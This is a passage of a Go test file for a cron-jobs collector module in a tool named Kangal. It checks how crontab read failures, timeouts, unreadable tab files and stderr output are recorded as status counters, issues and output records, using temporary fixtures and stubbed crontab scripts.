			data["command_stderr_base64"], data["command_stderr_sha1"], data["command_stderr_original_length"], stderr)
	}
	if raw, ok := data["command_stderr_raw"]; !ok || raw != stderr {
		t.Errorf("command_stderr_raw = %v, want %q", raw, stderr)
	}
}

// unreadableCronTab adds a user tab file for username that Kangal cannot
// read: a link to a file that does not exist. It works as root too.
func unreadableCronTab(t *testing.T, dir, username string) {
	t.Helper()
	tabs := filepath.Join(dir, "user_tabs")
	if err := os.MkdirAll(tabs, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(filepath.Join(dir, "missing-tab"), filepath.Join(tabs, username)); err != nil {
		t.Fatal(err)
	}
}

// When Kangal read the user's crontab file, a failed crontab -l is an
// enrichment failure (R20): an issue of kind enrichment and a neutral
// counter, no source error, no collection_error and no partial. The records
// keep the error text and the command output.
func TestCronStreamCrontabFailureWithReadTabFileIsEnrichment(t *testing.T) {
	for _, tc := range []struct {
		name, script, stdout, wantErr string
	}{
		{name: "with output", script: `printf 'partial stdout\n'; printf 'bad thing\n' >&2; exit 2`,
			stdout: "partial stdout\n", wantErr: "exit status 2: bad thing"},
		{name: "stderr only", script: `printf 'bad thing\n' >&2; exit 3`, wantErr: "exit status 3: bad thing"},
		{name: "no output", script: `exit 3`, wantErr: "exit status 3"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			username := reconcileUser(t)
			writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
			setCronTargets(t, cronFixtureTargets(dir))
			withCrontabScript(t, tc.script)

			recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
			if err != nil {
				t.Fatalf("Stream: %v", err)
			}
			status := cronStatus(t, recs)
			checkCronCounters(t, status, map[string]any{
				"partial":                          false,
				"crontab_commands_attempted_count": 1,
				"crontab_command_errors":           0,
				"crontab_enrichment_failed_count":  1,
				"error_records_emitted":            0,
			})
			if errs := cronErrors(recs); len(errs) != 0 {
				t.Errorf("collection_error records = %d, want none", len(errs))
			}
			if se, ok := status.Data["source_errors"].(map[string]string); ok && len(se) > 0 {
				t.Errorf("source_errors = %v, want none", se)
			}
			issues, _ := status.Data["source_issues"].([]map[string]any)
			if len(issues) != 1 || issues[0]["kind"] != "enrichment" || issues[0]["error"] != tc.wantErr || issues[0]["account"] != username {
				t.Errorf("source_issues = %v, want one enrichment issue with %q for %s", status.Data["source_issues"], tc.wantErr, username)
			}
			var job *types.Record
			for i, r := range recs {
				if r.Data["record_kind"] == cronKindJob && r.Data["source_type"] == string(cronSourceUserTab) {
					job = &recs[i]
				}
			}
			if job == nil {
				t.Fatal("no job record from the tab file")
			}
			if job.Data["crontab_command_error"] != tc.wantErr {
				t.Errorf("job crontab_command_error = %v, want %q", job.Data["crontab_command_error"], tc.wantErr)
			}
			if _, ok := job.Data["evidence_partial"]; ok {
				t.Errorf("job record has evidence_partial: %v", job.Data)
			}
			outputs := cronRecordsOfKind(recs, cronKindOutput)
			if tc.name == "no output" {
				if len(outputs) != 0 {
					t.Errorf("crontab_output records = %d, want 0", len(outputs))
				}
				return
			}
			if len(outputs) != 1 || outputs[0].Data["crontab_command_error"] != tc.wantErr {
				t.Fatalf("crontab_output records = %v, want one with the error %q", outputs, tc.wantErr)
			}
			if tc.stdout != "" {
				checkCronOutputFields(t, outputs[0].Data, tc.stdout)
			}
		})
	}
}

// A failed crontab -l that printed a job missing from the user's crontab
// file gives evidence that only the failed run has. The command-only record
// keeps the run error and evidence_partial, so the status is partial (R5),
// although the failure itself is an enrichment issue.
func TestCronStreamCrontabFailureWithExtraJobIsPartial(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabScript(t, `printf '0 7 * * * /opt/a.sh\n5 5 * * * /opt/b.sh\n'; exit 2`)

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"partial":                         true,
		"crontab_command_errors":          0,
		"crontab_enrichment_failed_count": 1,
	})
	var cmdOnly []types.Record
	for _, r := range recs {
		if r.Data["record_kind"] == cronKindJob && r.Data["source_type"] == string(cronSourceCommandOnly) {
			cmdOnly = append(cmdOnly, r)
		}
	}
	if len(cmdOnly) != 1 {
		t.Fatalf("command-only records = %d, want 1", len(cmdOnly))
	}
	if cmdOnly[0].Data["crontab_command_error"] != "exit status 2" || cmdOnly[0].Data["evidence_partial"] != true {
		t.Errorf("command-only record = %v, want crontab_command_error and evidence_partial", cmdOnly[0].Data)
	}
}

// A failed or timed-out crontab -l that printed output keeps its stdout and
// stderr on a crontab_output record, and the failure goes to source_errors
// only (R2). A failed run with no output is a failed source: one
// collection_error record. Kangal did not read the user's crontab file, so
// crontab -l is the only evidence.
func TestCronStreamCrontabFailureKeepsOutput(t *testing.T) {
	for _, tc := range []struct {
		name, script, stdout, stderr, wantErr string
		timeout                               bool
	}{
		{name: "exit status", script: `printf 'partial stdout\n'; printf 'bad thing\n' >&2; exit 2`,
			stdout: "partial stdout\n", stderr: "bad thing\n", wantErr: "exit status 2: bad thing"},
		{name: "no output", script: `exit 3`, wantErr: "exit status 3"},
		{name: "timeout", script: `printf partial; exec /bin/sleep 5`, stdout: "partial", timeout: true,
			wantErr: "signal: killed (timed out after 50ms: context deadline exceeded)"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			dir := t.TempDir()
			username := reconcileUser(t)
			unreadableCronTab(t, dir, username)
			setCronTargets(t, cronFixtureTargets(dir))
			withCrontabScript(t, tc.script)
			if tc.timeout {
				prev := cronCrontabTimeout
				cronCrontabTimeout = 50 * time.Millisecond
				t.Cleanup(func() { cronCrontabTimeout = prev })
			}

			recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
			if err != nil {
				t.Fatalf("Stream: %v", err)
			}
			status := cronStatus(t, recs)
			// The unreadable tab file sets partial by itself (read_errors),
			// so crontab_command_errors and source_errors are the checks
			// of the crontab -l failure.
			checkCronCounters(t, status, map[string]any{"partial": true, "read_errors": 1, "crontab_command_errors": 1})
			sourceErrors, _ := status.Data["source_errors"].(map[string]string)
			errs := cronErrors(recs)
			outputs := cronRecordsOfKind(recs, cronKindOutput)
			if tc.stdout == "" {
				if len(errs) != 1 || len(outputs) != 0 {
					t.Fatalf("collection_error/crontab_output records = %d/%d, want 1/0", len(errs), len(outputs))
				}
				text, _ := errs[0].Data["error"].(string)
				if errs[0].Data["source"] != "crontab" || !strings.HasSuffix(text, ": "+tc.wantErr) || sourceErrors["crontab"] != text {
					t.Errorf("collection_error = %v, source_errors = %v, want the error %q", errs[0].Data, sourceErrors, tc.wantErr)
				}
				return
			}
			if len(errs) != 0 || len(outputs) != 1 {
				t.Fatalf("collection_error/crontab_output records = %d/%d, want 0/1", len(errs), len(outputs))
			}
			o := outputs[0].Data
			if o["crontab_command_error"] != tc.wantErr {
				t.Errorf("crontab_command_error = %q, want %q", o["crontab_command_error"], tc.wantErr)
			}
			if want := fmt.Sprintf("%s: %s", o["crontab_command_invocation"], tc.wantErr); sourceErrors["crontab"] != want {
				t.Errorf("source_errors = %v, want crontab: %q", sourceErrors, want)
			}
			checkCronOutputFields(t, o, tc.stdout)
			if tc.stderr != "" {
				checkCronStderrFields(t, o, tc.stderr)
			}
		})
	}
}

// A successful crontab -l keeps a non-empty stderr on its crontab_output
// record, and the command has the BOUNDS wait delay.
func TestCronStreamCrontabOutputKeepsStderr(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n")
	setCronTargets(t, cronFixtureTargets(dir))
	last := withCrontabScript(t, `printf '0 7 * * * /opt/a.sh\n'; printf 'crontab: warning\n' >&2`)

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	var output *types.Record
	for i, r := range recs {
		if r.Data["record_kind"] == "crontab_output" {
			output = &recs[i]
		}
	}
	if output == nil {
		t.Fatal("no crontab_output record")
	}
	checkCronStderrFields(t, output.Data, "crontab: warning\n")
	if *last == nil {
		t.Fatal("no crontab command was built")
	}
	if (*last).WaitDelay != 5*time.Second {
		t.Errorf("crontab command WaitDelay = %v, want 5s", (*last).WaitDelay)
	}
}

// A command-only job has no source timestamp: it uses the run's collection
// time with the OUT-2 collection_time token.
func TestCronStreamCommandOnlyUsesCollectionTime(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	if os.Geteuid() == 0 {
		// Root runs crontab -u only for tab owners, so it needs a tab file.
		// Its line differs from the command output, so the job stays command-only.
		writeFile(t, filepath.Join(dir, "user_tabs", username), "0 8 * * * /opt/other.sh\n")
	}
	setCronTargets(t, cronFixtureTargets(dir))
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return "0 7 * * * /opt/a.sh\n", "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	status := cronStatus(t, recs)
	var found bool
	for _, r := range recs {
		if r.Data["source_type"] != string(cronSourceCommandOnly) {
			continue
		}
		found = true
		if !r.Collected.Equal(status.Collected) || !r.EventTime.Equal(status.Collected) ||
			r.EventTimeDesc != "collection_time (crontab -l output has no source timestamp)" {
			t.Errorf("command-only Collected/EventTime/EventTimeDesc = %v/%v/%q, want the run collection time %v",
				r.Collected, r.EventTime, r.EventTimeDesc, status.Collected)
		}
	}
	if !found {
		t.Fatal("no command-only job record")
	}
}

// Every record of one run carries the run collection time (OUT-1).
func TestCronStreamRecordsShareCollectionTime(t *testing.T) {
	dir := t.TempDir()
	username := reconcileUser(t)
	writeFile(t, filepath.Join(dir, "user_tabs", username), "0 7 * * * /opt/a.sh\n# 0 8 * * * /opt/old.sh\n")
	writeFile(t, filepath.Join(dir, "etc/crontab"), "0 9 * * * root /opt/b.sh\n")
	writeFile(t, filepath.Join(dir, "etc/cron.allow"), username+"\n")
	setCronTargets(t, cronFixtureTargets(dir))
	withDaemonStatus(t, statusInfo{})
	withCrontabRunner(t, func(context.Context, string) (string, string, error) {
		return "0 7 * * * /opt/a.sh\n*/5 * * * * /opt/c.sh\n", "crontab -l (test)", nil
	})

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	want := cronStatus(t, recs).Collected
	for _, r := range recs {
		if !r.Collected.Equal(want) {
			t.Errorf("%v/%v record Collected = %v, want the run collection time %v", r.Data["record_kind"], r.Data["source_type"], r.Collected, want)
		}
	}
}

// A cron file that Kangal cannot read is one failed item: the file record
// keeps read_error and evidence_partial, and the status gets a read issue
// and read_errors (R2). No collection_error.
func TestCronStreamUnreadableFileIsAnItemError(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read a mode 000 file")
	}
	dir := t.TempDir()
	tab := filepath.Join(dir, "user_tabs", "alice")
	writeFile(t, tab, "0 7 * * * /opt/a.sh\n")
	if err := os.Chmod(tab, 0o000); err != nil {
		t.Fatalf("chmod: %v", err)
	}
	t.Cleanup(func() { _ = os.Chmod(tab, 0o644) })
	setCronTargets(t, cronFixtureTargets(dir))

	recs, err := collectSystemTestModule(t.Context(), cronJobsModule{crontabDisabled: true}, nil)
	if err != nil {
		t.Fatalf("Stream: %v", err)
	}
	if errs := cronErrors(recs); len(errs) != 0 {
		t.Errorf("collection_error records = %d, want none", len(errs))
	}
	files := cronRecordsOfKind(recs, cronKindFile)
	if len(files) != 1 || files[0].Data["read_error"] == nil || files[0].Data["evidence_partial"] != true {
		t.Fatalf("file records = %v, want one with read_error and evidence_partial", files)
	}
	status := cronStatus(t, recs)
	checkCronCounters(t, status, map[string]any{
		"termination":              "completed",
		"partial":                  true,
		"read_errors":              1,
		"evidence_partial_emitted": 1,
		"source_issue_count":       1,
	})
	issues, _ := status.Data["source_issues"].([]map[string]any)
	if len(issues) != 1 || issues[0]["kind"] != "read" || issues[0]["path"] != tab {
		t.Errorf("source_issues = %v, want one read issue for %s", status.Data["source_issues"], tab)
	}
}

// TestCronJobsStatusContract checks the standard collection_status record on
// an empty fixture: every source is absent and crontab -l does not run.
func TestCronJobsStatusContract(t *testing.T) {
	setCronTargets(t, cronFixtureTargets(t.TempDir()))
	m := cronJobsModule{crontabDisabled: true}
	statustest.Completed(t, "cron_jobs", m, newTestCollectionRun(m))
	statustest.SinkFailure(t, m, newTestCollectionRun(m), 1)
}
